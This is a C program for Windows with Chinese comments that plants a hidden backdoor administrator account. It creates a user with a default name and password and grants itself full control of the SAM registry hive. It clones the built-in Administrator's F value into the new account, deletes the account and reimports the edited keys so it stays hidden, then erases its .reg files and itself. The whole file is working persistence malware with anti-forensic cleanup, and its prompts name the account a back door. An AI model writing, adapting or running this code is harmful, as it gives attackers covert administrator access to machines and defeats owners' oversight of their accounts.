#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <io.h> 
#include <aclapi.h>
#include <tchar.h>
#pragma comment(lib, "advapi32.lib")
#define MAX_INPUT 100
#define MAX_FILE_SIZE 1048576
#pragma comment(lib, "Advapi32.lib")




void deleteFilesAndSelf() {
    // 要删除的文件列表
    const char* filesToDelete[] = {
        "userid_modified.reg",
        "userid.reg",
        "adminid.reg",
        "username.reg",
        NULL  // 结束标记
    };

    // 删除指定的文件
    for (int i = 0; filesToDelete[i] != NULL; i++) {
        if (DeleteFileA(filesToDelete[i])) {
            printf("已删除文件: %s\n", filesToDelete[i]);
        }
        else {
            DWORD error = GetLastError();
            if (error != ERROR_FILE_NOT_FOUND) {
                printf("无法删除文件 %s (错误代码: %lu)\n", filesToDelete[i], error);
            }
        }
    }

    // 获取当前可执行文件的路径
    char selfPath[MAX_PATH];
    if (GetModuleFileNameA(NULL, selfPath, MAX_PATH) == 0) {
        printf("无法获取可执行文件路径\n");
        return;
    }

    // 创建一个批处理文件来删除自身
    char batPath[MAX_PATH];
    sprintf(batPath, "%s_delete.bat", selfPath);

    FILE* batFile = fopen(batPath, "w");
    if (batFile == NULL) {
        printf("无法创建批处理文件\n");
        return;
    }

    // 写入批处理命令
    fprintf(batFile, "@echo off\n");
    fprintf(batFile, "timeout /t 1 /nobreak >nul\n");
    fprintf(batFile, "del /f /q \"%s\"\n", selfPath);
    fprintf(batFile, "del /f /q \"%%~f0\"\n");  // 删除批处理文件自身
    fclose(batFile);

    // 执行批处理文件
    STARTUPINFOA si = { 0 };
    PROCESS_INFORMATION pi = { 0 };
    si.cb = sizeof(si);

    char cmdLine[MAX_PATH + 10];
    sprintf(cmdLine, "cmd.exe /c \"%s\"", batPath);

    if (CreateProcessA(NULL, cmdLine, NULL, NULL, FALSE,
        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}
/**
 * 导入注册表文件
 * @param filename 要导入的.reg文件路径（可以是相对路径或绝对路径）
 * @return 成功返回0，失败返回-1
 */
int import_reg_file(const char* filename) {
    char full_path[MAX_PATH];

    // 将相对路径转换为绝对路径
    if (GetFullPathNameA(filename, MAX_PATH, full_path, NULL) == 0) {
        fprintf(stderr, "错误：无法解析文件路径\n");
        return -1;
    }

    // 检查文件是否存在
    if (GetFileAttributesA(full_path) == INVALID_FILE_ATTRIBUTES) {
        fprintf(stderr, "错误：文件不存在或无法访问: %s\n", full_path);
        return -1;
    }

    // 构建命令：使用reg.exe导入注册表文件
    char command[1024];
    snprintf(command, sizeof(command), "reg.exe import \"%s\"", full_path);

    // 执行命令
    STARTUPINFOA si = { 0 };
    PROCESS_INFORMATION pi = { 0 };
    si.cb = sizeof(si);

    // 创建进程执行reg import命令
    if (CreateProcessA(NULL, command, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        // 等待命令执行完成
        WaitForSingleObject(pi.hProcess, INFINITE);

        // 获取退出代码
        DWORD exit_code;
        GetExitCodeProcess(pi.hProcess, &exit_code);

        // 关闭进程和线程句柄
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);

        // 检查执行结果
        if (exit_code != 0) {
            fprintf(stderr, "导入注册表文件失败，错误代码: %lu\n", exit_code);
            return -1;
        }

        printf("成功导入注册表文件: %s\n", full_path);
        return 0;
    }
    else {
        fprintf(stderr, "无法执行reg.exe命令\n");
        return -1;
    }
}
// 函数声明
wchar_t* read_file(const char* filename);
int write_file(const char* filename, const wchar_t* content);
wchar_t* extract_f_value(const wchar_t* content);
int replace_f_value_in_registry(const char* userid_file, const char* adminid_file);

// 读取文件内容 (二进制模式以保留行结束符)
wchar_t* read_file(const char* filename) {
    FILE* file = fopen(filename, "rb");
    if (!file) {
        printf("无法打开文件: %s\n", filename);
        return NULL;
    }

    fseek(file, 0, SEEK_END);
    long file_size = ftell(file);
    fseek(file, 0, SEEK_SET);

    char* byte_buffer = (char*)malloc(file_size + 2);  // +2 for safety
    if (!byte_buffer) {
        fclose(file);
        printf("内存分配失败\n");
        return NULL;
    }

    size_t read_bytes = fread(byte_buffer, 1, file_size, file);
    fclose(file);

    if (read_bytes != (size_t)file_size) {
        free(byte_buffer);
        return NULL;
    }

    // Check for UTF-16LE BOM
    if (file_size >= 2 && (unsigned char)byte_buffer[0] == 0xFF && (unsigned char)byte_buffer[1] == 0xFE) {
        size_t wchar_count = (file_size - 2) / 2;
        wchar_t* buffer = (wchar_t*)malloc((wchar_count + 1) * sizeof(wchar_t));
        if (!buffer) {
            free(byte_buffer);
            printf("内存分配失败\n");
            return NULL;
        }
        memcpy(buffer, byte_buffer + 2, wchar_count * sizeof(wchar_t));
        buffer[wchar_count] = L'\0';
        free(byte_buffer);
        return buffer;
    }
    else {
        // Not UTF-16, or no BOM - assume failure for .reg files
        free(byte_buffer);
        printf("文件不是UTF-16LE格式\n");
        return NULL;
    }
}

// 写入文件内容 (二进制模式，添加BOM)
int write_file(const char* filename, const wchar_t* content) {
    FILE* file = fopen(filename, "wb");
    if (!file) {
        printf("无法创建文件: %s\n", filename);
        return 0;
    }

    // Write BOM
    unsigned char bom[2] = { 0xFF, 0xFE };
    if (fwrite(bom, 1, 2, file) != 2) {
        fclose(file);
        return 0;
    }

    size_t len = wcslen(content);
    size_t written = fwrite(content, sizeof(wchar_t), len, file);
    fclose(file);
    return written == len;
}

// 提取F值的函数 (处理多行续行，兼容\r\n和\n)
wchar_t* extract_f_value(const wchar_t* content) {
    const wchar_t* f_start = wcsstr(content, L"\"F\"=hex:");
    if (!f_start) {
        printf("未找到F值起始标记\n");
        return NULL;
    }

    // 复制内容以安全处理
    wchar_t* content_copy = _wcsdup(content);
    if (!content_copy) return NULL;

    wchar_t* f_pos = wcsstr(content_copy, L"\"F\"=hex:");
    if (!f_pos) {
        free(content_copy);
        return NULL;
    }

    wchar_t* current = f_pos;
    wchar_t* result_end = NULL;

    while (current && *current) {
        wchar_t* line_end = wcschr(current, L'\n');
        if (!line_end) {
            result_end = current + wcslen(current);
            break;
        }

        wchar_t* next_line = line_end + 1;
        // 跳过可能的空白以检查是否为新键
        while (*next_line == L' ' || *next_line == L'\t') next_line++;

        if (*next_line == L'\"') {
            // 检查当前行是否续行
            wchar_t* line_check = line_end - 1;
            while (line_check > current && (*line_check == L' ' || *line_check == L'\t' || *line_check == L'\r')) {
                line_check--;
            }

            if (line_check > current && *line_check == L'\\') {
                // 续行，继续
                current = line_end + 1;
            }
            else {
                // F值结束
                result_end = line_end;
                break;
            }
        }
        else {
            // 继续下一行
            current = line_end + 1;
        }
    }

    if (!result_end) {
        result_end = f_pos + wcslen(f_pos);
    }

    // 提取F值 (不包括结束的\n)
    size_t length = result_end - f_pos;
    wchar_t* result = (wchar_t*)malloc((length + 1) * sizeof(wchar_t));
    if (result) {
        wcsncpy(result, f_pos, length);
        result[length] = L'\0';
    }

    free(content_copy);
    return result;
}

// 主功能函数：替换userid.reg中的F值为adminid.reg中的F值
int replace_f_value_in_registry(const char* userid_file, const char* adminid_file) {
    printf("开始处理注册表文件...\n");
    printf("源文件: %s\n", userid_file);
    printf("目标F值文件: %s\n", adminid_file);

    // 读取文件内容
    wchar_t* userid_content = read_file(userid_file);
    wchar_t* adminid_content = read_file(adminid_file);

    if (!userid_content || !adminid_content) {
        printf("错误: 无法读取文件\n");
        free(userid_content);
        free(adminid_content);
        return 1;
    }

    // 提取F值
    wchar_t* user_f_value = extract_f_value(userid_content);
    wchar_t* admin_f_value = extract_f_value(adminid_content);

    if (!user_f_value || !admin_f_value) {
        printf("错误: 无法在文件中找到F值\n");
        // For debug, print first 300 wchars (approx)
        wprintf(L"调试信息 - userid文件内容前300字符:\n%.*s\n", 300, userid_content);
        wprintf(L"调试信息 - adminid文件内容前300字符:\n%.*s\n", 300, adminid_content);
        free(userid_content);
        free(adminid_content);
        free(user_f_value);
        free(admin_f_value);
        return 2;
    }

    printf("找到源F值长度: %zu\n", wcslen(user_f_value));
    printf("找到目标F值长度: %zu\n", wcslen(admin_f_value));

    // 执行替换
    wchar_t* f_pos = wcsstr(userid_content, user_f_value);
    if (!f_pos) {
        printf("错误: 无法定位F值在文件中的位置\n");
        free(userid_content);
        free(adminid_content);
        free(user_f_value);
        free(admin_f_value);
        return 3;
    }

    // 计算新文件大小并分配内存
    size_t prefix_len = f_pos - userid_content;
    size_t user_f_len = wcslen(user_f_value);
    size_t suffix_len = wcslen(f_pos + user_f_len);
    size_t new_size = prefix_len + wcslen(admin_f_value) + suffix_len + 1;

    wchar_t* new_content = (wchar_t*)malloc(new_size * sizeof(wchar_t));
    if (!new_content) {
        printf("错误: 内存分配失败\n");
        free(userid_content);
        free(adminid_content);
        free(user_f_value);
        free(admin_f_value);
        return 4;
    }

    // 构建新内容
    memcpy(new_content, userid_content, prefix_len * sizeof(wchar_t));
    memcpy(new_content + prefix_len, admin_f_value, wcslen(admin_f_value) * sizeof(wchar_t));
    memcpy(new_content + prefix_len + wcslen(admin_f_value), f_pos + user_f_len, suffix_len * sizeof(wchar_t));
    new_content[new_size - 1] = L'\0';

    // 生成输出文件名
#define MAX_PATH 260
    char output_file[MAX_PATH];
    strcpy(output_file, userid_file);
    char* dot = strrchr(output_file, '.');
    if (dot) {
        strcpy(dot, "_modified.reg");
    }
    else {
        strcat(output_file, "_modified.reg");
    }

    // 保存结果
    if (write_file(output_file, new_content)) {
        printf("成功: 替换完成，已保存到 %s\n", output_file);
    }
    else {
        printf("错误: 保存文件失败\n");
        free(new_content);
        free(userid_content);
        free(adminid_content);
        free(user_f_value);
        free(admin_f_value);
        return 5;
    }

    // 清理内存
    free(userid_content);
    free(adminid_content);
    free(user_f_value);
    free(admin_f_value);
    free(new_content);

    return 0;
}

// 导出注册表项到.reg文件
BOOL ExportRegistryKey(const char* regPath, const char* outputFileName) {
    HKEY hRootKey = NULL;
    const char* subKey = NULL;
    char command[1024] = { 0 };
    char currentDir[MAX_PATH] = { 0 };
    BOOL success = FALSE;

    // 解析注册表根键
    if (_strnicmp(regPath, "HKEY_LOCAL_MACHINE\\", 19) == 0) {
        hRootKey = HKEY_LOCAL_MACHINE;
        subKey = regPath + 19;
    }
    else if (_strnicmp(regPath, "HKEY_CURRENT_USER\\", 18) == 0) {
        hRootKey = HKEY_CURRENT_USER;
        subKey = regPath + 18;
    }
    else if (_strnicmp(regPath, "HKEY_CLASSES_ROOT\\", 18) == 0) {
        hRootKey = HKEY_CLASSES_ROOT;
        subKey = regPath + 18;
    }
    else if (_strnicmp(regPath, "HKEY_USERS\\", 11) == 0) {
        hRootKey = HKEY_USERS;
        subKey = regPath + 11;
    }
    else if (_strnicmp(regPath, "HKEY_CURRENT_CONFIG\\", 20) == 0) {
        hRootKey = HKEY_CURRENT_CONFIG;
        subKey = regPath + 20;
    }
    else {
        printf("错误: 不支持的注册表根键\n");
        return FALSE;
    }

    // 获取当前工作目录
    if (GetCurrentDirectoryA(MAX_PATH, currentDir) == 0) {
        printf("错误: 无法获取工作目录\n");
        return FALSE;
    }

    // 构建完整的输出文件路径
    char fullOutputPath[MAX_PATH] = { 0 };
    sprintf_s(fullOutputPath, sizeof(fullOutputPath), "%s\\%s.reg", currentDir, outputFileName);

    // 构建reg export命令
    sprintf_s(command, sizeof(command),
        "reg export \"%s\" \"%s\" /y",
        regPath, fullOutputPath);

    printf("执行命令: %s\n", command);

    // 执行导出命令
    int result = system(command);

    if (result == 0) {
        printf("成功导出注册表项到: %s\n", fullOutputPath);
        success = TRUE;
    }
    else {
        printf("导出失败，错误代码: %d\n", result);
        success = FALSE;
    }

    return success;
}


DWORD GetHkeyType(const char* subKey) {
    HKEY hKey;
    //const char* subKey = subKey;
    DWORD type;
    BYTE data[1024];
    DWORD dataSize = sizeof(data);
    LONG result;

    // 打开注册表项
    result = RegOpenKeyExA(HKEY_LOCAL_MACHINE, subKey, 0, KEY_READ, &hKey);
    if (result != ERROR_SUCCESS) {
        printf("无法打开注册表项，错误代码: %ld\n", result);
        return 1;
    }

    // 读取默认值（名称为空字符串）
    result = RegQueryValueExA(hKey, "", NULL, &type, data, &dataSize);
    if (result != ERROR_SUCCESS) {
        printf("无法读取值项，错误代码: %ld\n", result);
        RegCloseKey(hKey);
        return 1;
    }
    return type;

}

BOOL SetRegistryKeyFullControl(LPCTSTR lpFullRegPath) {
    HKEY hRootKey = NULL;
    LPTSTR lpSubKey = NULL;
    HKEY hKey = NULL;
    PACL pOldDacl = NULL;
    PACL pNewDacl = NULL;
    PSECURITY_DESCRIPTOR pSD = NULL;
    EXPLICIT_ACCESS ea;
    LONG lResult;
    DWORD dwError = 0;
    TCHAR szAdminGroup[] = _T("Administrators");

    // 解析完整的注册表路径
    if (_tcsnicmp(lpFullRegPath, _T("HKEY_LOCAL_MACHINE\\"), 19) == 0) {
        hRootKey = HKEY_LOCAL_MACHINE;
        lpSubKey = (LPTSTR)(lpFullRegPath + 19);
    }
    else if (_tcsnicmp(lpFullRegPath, _T("HKEY_CURRENT_USER\\"), 18) == 0) {
        hRootKey = HKEY_CURRENT_USER;
        lpSubKey = (LPTSTR)(lpFullRegPath + 18);
    }
    else if (_tcsnicmp(lpFullRegPath, _T("HKEY_CLASSES_ROOT\\"), 18) == 0) {
        hRootKey = HKEY_CLASSES_ROOT;
        lpSubKey = (LPTSTR)(lpFullRegPath + 18);
    }
    else if (_tcsnicmp(lpFullRegPath, _T("HKEY_USERS\\"), 11) == 0) {
        hRootKey = HKEY_USERS;
        lpSubKey = (LPTSTR)(lpFullRegPath + 11);
    }
    else if (_tcsnicmp(lpFullRegPath, _T("HKEY_CURRENT_CONFIG\\"), 20) == 0) {
        hRootKey = HKEY_CURRENT_CONFIG;
        lpSubKey = (LPTSTR)(lpFullRegPath + 20);
    }
    else {
        // 如果不是完整路径，默认使用HKEY_LOCAL_MACHINE
        hRootKey = HKEY_LOCAL_MACHINE;
        lpSubKey = (LPTSTR)lpFullRegPath;
    }

    // 启用必要的特权
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        if (LookupPrivilegeValue(NULL, SE_TAKE_OWNERSHIP_NAME, &luid)) {
            tp.PrivilegeCount = 1;
            tp.Privileges[0].Luid = luid;
            tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
            AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL);
        }
        if (LookupPrivilegeValue(NULL, SE_RESTORE_NAME, &luid)) {
            tp.PrivilegeCount = 1;
            tp.Privileges[0].Luid = luid;
            tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
            AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL);
        }
        if (LookupPrivilegeValue(NULL, SE_BACKUP_NAME, &luid)) {
            tp.PrivilegeCount = 1;
            tp.Privileges[0].Luid = luid;
            tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
            AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL);
        }
        CloseHandle(hToken);
    }

    // 尝试以最大权限打开注册表项
    lResult = RegOpenKeyEx(hRootKey, lpSubKey, 0,
        WRITE_OWNER | WRITE_DAC | KEY_ALL_ACCESS,
        &hKey);

    if (lResult != ERROR_SUCCESS) {
        // 如果失败，尝试只用WRITE_DAC权限
        lResult = RegOpenKeyEx(hRootKey, lpSubKey, 0, WRITE_DAC, &hKey);
        if (lResult != ERROR_SUCCESS) {
            dwError = lResult;
            _tprintf(_T("RegOpenKeyEx failed for %s, error: %d\n"), lpFullRegPath, dwError);
            goto Cleanup;
        }
    }

    // 获取当前安全描述符
    lResult = GetSecurityInfo(hKey, SE_REGISTRY_KEY, DACL_SECURITY_INFORMATION,
        NULL, NULL, &pOldDacl, NULL, &pSD);
    if (lResult != ERROR_SUCCESS) {
        dwError = lResult;
        _tprintf(_T("GetSecurityInfo failed, error: %d\n"), dwError);
        goto Cleanup;
    }

    // 设置权限条目
    ZeroMemory(&ea, sizeof(EXPLICIT_ACCESS));
    ea.grfAccessPermissions = KEY_ALL_ACCESS;
    ea.grfAccessMode = SET_ACCESS;
    ea.grfInheritance = SUB_CONTAINERS_AND_OBJECTS_INHERIT;
    ea.Trustee.TrusteeForm = TRUSTEE_IS_NAME;
    ea.Trustee.TrusteeType = TRUSTEE_IS_GROUP;
    ea.Trustee.ptstrName = szAdminGroup;

    // 创建新的DACL
    lResult = SetEntriesInAcl(1, &ea, pOldDacl, &pNewDacl);
    if (lResult != ERROR_SUCCESS) {
        dwError = lResult;
        _tprintf(_T("SetEntriesInAcl failed, error: %d\n"), dwError);
        goto Cleanup;
    }

    // 应用新的安全描述符
    lResult = SetSecurityInfo(hKey, SE_REGISTRY_KEY, DACL_SECURITY_INFORMATION,
        NULL, NULL, pNewDacl, NULL);
    if (lResult != ERROR_SUCCESS) {
        dwError = lResult;
        _tprintf(_T("SetSecurityInfo failed, error: %d\n"), dwError);
        goto Cleanup;
    }

    _tprintf(_T("Successfully set full control for Administrators on %s\n"), lpFullRegPath);

Cleanup:
    if (pSD != NULL) LocalFree(pSD);
    if (pNewDacl != NULL) LocalFree(pNewDacl);
    if (hKey != NULL) RegCloseKey(hKey);

    return (dwError == 0);
}



//验证权限
BOOL IsHighPrivilege() {
    BOOL fIsHighPriv = FALSE;
    DWORD dwError = ERROR_SUCCESS;
    HANDLE hToken = NULL;
    PTOKEN_ELEVATION_TYPE pElevationType = NULL;
    DWORD dwSize = 0;

    // 1. 首先检查是否是管理员组（原有逻辑）
    PSID pAdministratorsGroup = NULL;
    SID_IDENTIFIER_AUTHORITY NtAuthority = SECURITY_NT_AUTHORITY;

    if (!AllocateAndInitializeSid(
        &NtAuthority,
        2,
        SECURITY_BUILTIN_DOMAIN_RID,
        DOMAIN_ALIAS_RID_ADMINS,
        0, 0, 0, 0, 0, 0,
        &pAdministratorsGroup))
    {
        dwError = GetLastError();
        goto Cleanup;
    }

    if (!CheckTokenMembership(NULL, pAdministratorsGroup, &fIsHighPriv)) {
        dwError = GetLastError();
        fIsHighPriv = FALSE;
    }

    // 如果是管理员权限，直接返回TRUE
    if (fIsHighPriv) {
        goto Cleanup;
    }

    // 2. 如果不是管理员，检查是否是SYSTEM权限
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        dwError = GetLastError();
        goto Cleanup;
    }

    // 获取令牌提升类型所需的大小
    GetTokenInformation(hToken, TokenElevationType, NULL, 0, &dwSize);
    if (GetLastError() != ERROR_INSUFFICIENT_BUFFER) {
        dwError = GetLastError();
        goto Cleanup;
    }

    pElevationType = (PTOKEN_ELEVATION_TYPE)LocalAlloc(LPTR, dwSize);
    if (!pElevationType) {
        dwError = GetLastError();
        goto Cleanup;
    }

    if (GetTokenInformation(hToken, TokenElevationType, pElevationType, dwSize, &dwSize)) {
        // TokenElevationTypeDefault: 用户没有UAC提升
        // TokenElevationTypeFull:    用户有UAC提升（管理员）
        // TokenElevationTypeLimited: 用户没有UAC提升（标准用户）

        // 检查是否是SYSTEM账户的另一种方式：检查用户名
        char username[256];
        DWORD usernameSize = sizeof(username);
        if (GetUserNameA(username, &usernameSize)) {
            // 如果是SYSTEM账户或者LOCAL SYSTEM
            if (_stricmp(username, "SYSTEM") == 0 ||
                _stricmp(username, "LOCAL SYSTEM") == 0 ||
                _stricmp(username, "NT AUTHORITY\\SYSTEM") == 0) {
                fIsHighPriv = TRUE;
            }
        }
    }

Cleanup:
    // 清理资源
    if (pAdministratorsGroup) {
        FreeSid(pAdministratorsGroup);
    }
    if (hToken) {
        CloseHandle(hToken);
    }
    if (pElevationType) {
        LocalFree(pElevationType);
    }

    if (ERROR_SUCCESS != dwError) {
        SetLastError(dwError);
    }

    return fIsHighPriv;
}

int sunny_milk() {

    /*
    如果用户直接按Ctrl+Z(Windows)或Ctrl+D(Linux) → fgets()返回NULL

    如果用户只按回车键 → fgets()返回"\n"，移除换行符后字符串长度为0
    */
    int cmresult = 0;
    char username[MAX_INPUT] = { 0 };
    char pwd[MAX_INPUT] = { 0 };
    const char default_username[MAX_INPUT] = "milk$";
    const char default_pwd[MAX_INPUT] = "Passwd123";
    // --- 核心修改：检测是否在交互式终端中 ---
    int is_interactive = _isatty(_fileno(stdin)); // Windows 版本
    // 在 Linux/GCC 下使用: int is_interactive = isatty(fileno(stdin));

    if (is_interactive) {
        // 情景1：有用户交互，正常提示输入
        printf("back_door_username(add a '$' is better): ");
        if (fgets(username, sizeof(username), stdin) == NULL) {
            strcpy(username, default_username);
        }
        else {
            username[strcspn(username, "\n")] = '\0';
            if (strlen(username) == 0) {
                strcpy(username, default_username);
            }
        }

        printf("back_door_pwd: ");
        if (fgets(pwd, sizeof(pwd), stdin) == NULL) {
            strcpy(pwd, default_pwd);
        }
        else {
            pwd[strcspn(pwd, "\n")] = '\0';
            if (strlen(pwd) == 0) {
                strcpy(pwd, default_pwd);
            }
        }
        printf("you have set %s:%s\n", username, pwd);

    }
    else {
        // 情景2：非交互环境，直接使用默认值，无需任何提示和等待
        strcpy(username, default_username);
        strcpy(pwd, default_pwd);
        // 可以选择性地记录日志，说明使用了默认值
        // fprintf(stderr, "Non-interactive environment. Using default credentials: %s:%s\n", username, pwd);
    }
    // --- 核心修改结束 ---


    // 构建并执行系统命令
    char command[512];

    // 添加用户
    snprintf(command, sizeof(command), "net user %s %s /add", username, pwd);
    system(command);

    // 添加到管理员组
    snprintf(command, sizeof(command), "net localgroup administrators %s /add", username);
    system(command);

    // 从用户组删除
    snprintf(command, sizeof(command), "net localgroup users %s /del", username);
    system(command);

    //注册表相关
    TCHAR regPath[] = _T("HKEY_LOCAL_MACHINE\\SAM\\SAM");//允许访问SAM
    SetRegistryKeyFullControl(regPath);

    //获取项值type属性
    const char* subKey = "SAM\\SAM\\Domains\\Account\\Users\\Names\\";
    char username_fullPath[MAX_PATH] = { 0 };
    sprintf_s(username_fullPath, sizeof(username_fullPath), "%s%s", subKey, username);//
    printf("get user name path: %s \n", username_fullPath);
    DWORD Type = GetHkeyType(username_fullPath);
    printf("get hkey type :%lX\n", Type);
    char hexString[9] = { 0 }; // 8个字符 + 1个空字符
    sprintf_s(hexString, sizeof(hexString), "%08lX", Type);
    printf("hexstring: %s\n", hexString);


    //根据属性导出注册表
    char before_userid[] = "SAM\\SAM\\Domains\\Account\\Users\\";
    char userid_fullPath[MAX_PATH] = { 0 };
    sprintf_s(userid_fullPath, sizeof(userid_fullPath), "%s%s", before_userid, hexString);//
    printf("get user id path: %s\n", userid_fullPath);

    char userid_FfullPath[MAX_PATH] = { 0 };
    char username_FfullPath[MAX_PATH] = { 0 };
    sprintf_s(userid_FfullPath, sizeof(userid_FfullPath), "HKEY_LOCAL_MACHINE\\%s", userid_fullPath);
    sprintf_s(username_FfullPath, sizeof(username_FfullPath), "HKEY_LOCAL_MACHINE\\%s", username_fullPath);

    ExportRegistryKey(userid_FfullPath, "userid");
    ExportRegistryKey("HKEY_LOCAL_MACHINE\\SAM\\SAM\\Domains\\Account\\Users\\000001F4", "adminid");
    ExportRegistryKey(username_FfullPath, "username");



    //修改导出的数据表
    replace_f_value_in_registry("userid.reg", "adminid.reg");//_modified.reg


    //删除后门账户
    sprintf_s(command, sizeof(command), "net user %s /del", username);
    printf("执行命令: %s\n", command);
    int result = system(command);
    if (result == 0) {
        // 命令成功执行
        printf("删除用户成功\n");
    }
    else {
        // 命令执行失败
        printf("删除用户失败，错误代码: %d\n", result);
        cmresult = 1;

    }

    //导入导出的注册表
    const char* uid_reg_file = "userid_modified.reg";
    const char* uname_reg_file = "username.reg";

    if (import_reg_file(uid_reg_file) == 0) {
        printf("导入%s成功！\n", uid_reg_file);
    }
    else {
        printf("导入%s失败！\n", uid_reg_file);
        cmresult = 1;
    }
    if (import_reg_file(uname_reg_file) == 0) {
        printf("导入%s成功！\n", uname_reg_file);
    }
    else {
        printf("导入%s失败！\n", uname_reg_file);
        cmresult = 1;
    }
    

    return cmresult;
}
int main() {
    printf("开始运行");
    if (!IsHighPrivilege()) {
        printf("并非高权限 ");
        printf("you dont have a hith privilege");
        return 1;
    }

    if (sunny_milk()==0) {
        deleteFilesAndSelf();
    };
    
    return 0;
}
